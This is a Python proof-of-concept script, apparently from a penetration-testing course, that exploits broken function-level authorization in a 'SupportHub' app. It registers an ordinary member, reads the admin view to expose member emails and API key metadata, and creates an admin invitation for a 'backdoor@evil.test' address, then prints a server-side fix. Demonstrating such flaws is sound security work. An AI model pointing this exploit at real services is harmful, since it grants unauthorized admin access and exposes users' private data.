#!/usr/bin/env python3
"""
SupportHub - PoC: broken function-level authorization (privilege escalation)
2IC80 penetration test | category: Authentication bypass

A freshly registered, lowest-privilege 'member' can call administration-only
endpoints, because the server never checks role or permissions. org_ok()
(app.py:210) only confirms the caller BELONGS to the org, never what they are
allowed to do, and the /api/admin* routes (app.py:254, 322, 324) call no
authorization check at all.

Impact: any member has full admin capability (read the member directory and
integration/key metadata, make an ADMIN invitation, trigger an org backup).

    python poc_broken_access_control.py
"""
import argparse, time
import poc_common as C


def check(code, label, expect_block=True):
    blocked = code in (401, 403)
    if expect_block and not blocked:
        print("    [!] VULN  %-42s -> %s  (expected 401/403)" % (label, code))
    elif blocked:
        print("    [ ] ok    %-42s -> %s  (authorization enforced)" % (label, code))
    else:
        print("    [*]       %-42s -> %s" % (label, code))
    return not blocked


def run(base):
    # 1. Create an ordinary member. /api/auth/register always assigns role
    #    'member' with minimal permissions (app.py:275).
    email = "attacker+%d@evil.test" % int(time.time() * 1000 % 1000000)
    code, d = C.register(base, email, "Att test")
    print("[1] registered lowest-privilege member: %s  (HTTP %s)" % (email, code))
    token = C.login(base, email)
    print(token)
    print("    logged in; role is 'member' with perms 'tickets:write,documents:read'")

    # 2. Read the organization administration view -- should be admin-only.
    print("\n[2] GET /api/admin  (member should be refused)")
    code, d = C.req("GET", base + "/api/admin", token=token)
    if check(code, "/api/admin", expect_block=True) and isinstance(d, dict):
        print("        leaked: %d members, %d API keys, %d webhooks, counts=%s"
              % (len(d.get("members", [])), len(d.get("api_keys", [])),
                 len(d.get("webhooks", [])), d.get("counts")))
        for m in d.get("members", [])[:3]:
            print("        - member %s is %s in %s" % (m.get("email"), m.get("role"), m.get("department")))
        for k in d.get("api_keys", [])[:2]:
            print("        - API key metadata exposed: %s (created %s)" % (k.get("name"), k.get("created_at")))

    # 3. Privilege escalation: invite a brand-new ADMIN while only a member.
    print("\n[3] POST /api/admin/invite {role: admin}  (member should be refused)")
    code, d = C.req("POST", base + "/api/admin/invite", token=token,
                    body={"email": "backdoor@evil.test", "role": "admin"})
    if check(code, "/api/admin/invite (role=admin)", expect_block=True):
        print("        a member just created an ADMIN invitation: %s" % (d,))


def main():
    ap = argparse.ArgumentParser(description=__doc__.strip().splitlines()[0])
    ap.add_argument("--url", default=C.DEFAULT_URL, help="target server")
    args = ap.parse_args()

    print("=" * 72)
    print("  SupportHub PoC | broken access control -> privilege escalation")
    print("=" * 72)
    print("[*] target: %s\n" % args.url)
    run(args.url)
    print("\n" + "-" * 72)
    print("  Fix: enforce role/permission server-side on every admin route, e.g.")
    print("       require membership.role == 'admin' (or an explicit permission)")
    print("       before serving /api/admin, /api/admin/invite, /api/admin/backup.")
    print("-" * 72)


if __name__ == "__main__":
    main()
